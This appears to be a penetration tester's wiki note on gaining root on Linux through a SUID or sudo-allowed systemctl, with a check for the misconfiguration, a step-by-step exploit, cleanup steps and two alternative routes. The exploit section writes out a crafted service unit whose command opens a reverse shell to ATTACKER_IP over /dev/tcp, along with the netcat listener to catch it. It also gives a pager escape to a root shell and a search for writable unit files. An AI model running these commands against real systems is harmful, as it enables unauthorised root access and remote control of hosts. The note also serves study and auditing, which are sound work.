---
title: "Systemctl"
created: 2026-03-11
updated: 2026-12-25
type: concept
tags: [concept, linux, privesc, suid]
---

`systemctl` controls systemd services, and services run as root unless their unit file says otherwise. If `systemctl` has the SUID bit, or sudo lets you run it, you can load a unit of your own and have systemd run any command as root.

# Check

```bash
ls -l "$(command -v systemctl)"     # SUID bit: -rwsr-xr-x
sudo -l                             # or a sudo rule for systemctl
```

`systemctl` is never SUID on a normal install, so the bit alone is a finding.

# Exploitation

Start a listener with `nc -lvnp 6666`, then create a unit file and start it. Add `sudo` in front of each `systemctl` if your access comes from a sudo rule:

```bash
TF=$(mktemp --suffix=.service)
chmod 644 "$TF"
cat > "$TF" << EOF
[Service]
Type=oneshot
ExecStart=/bin/bash -c "bash -i >& /dev/tcp/ATTACKER_IP/6666 0>&1"

[Install]
WantedBy=multi-user.target
EOF

systemctl link "$TF"
systemctl enable --now "$TF"
```

- **`link`** — makes systemd aware of a unit file outside its normal search path.
- **`enable --now`** — enables the unit and starts it immediately.

To run it again, start it by name, without the path:

```bash
systemctl start "$(basename "$TF")"
```

# Clean Up

```bash
systemctl disable --now "$(basename "$TF")"     # also removes the link
rm "$TF"
```

# Other Ways In

- **Pager escape** — `sudo systemctl status <unit>` opens its output in `less` when it doesn't fit the terminal, and `!sh` there gives a root shell. Newer systemd versions run the pager in **secure mode** when the effective UID isn't the owner of the login session, which blocks this unless `SYSTEMD_PAGERSECURE=0` reaches it.
- **Writable unit files** — if you can edit an existing root service's unit or the binary it runs, no `systemctl` rights are needed. Wait for a restart or reboot.

```bash
find /etc/systemd /lib/systemd -name '*.service' -writable 2>/dev/null
```

## Related Notes

- [[systemd]] — units, timers and hardening behind it
- [[SUID & SGID Files]]
- [[Sudo Exploitation]]

## References

- [systemd manual: systemctl(1)](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html)
- [GTFOBins: systemctl](https://gtfobins.org/gtfobins/systemctl/)
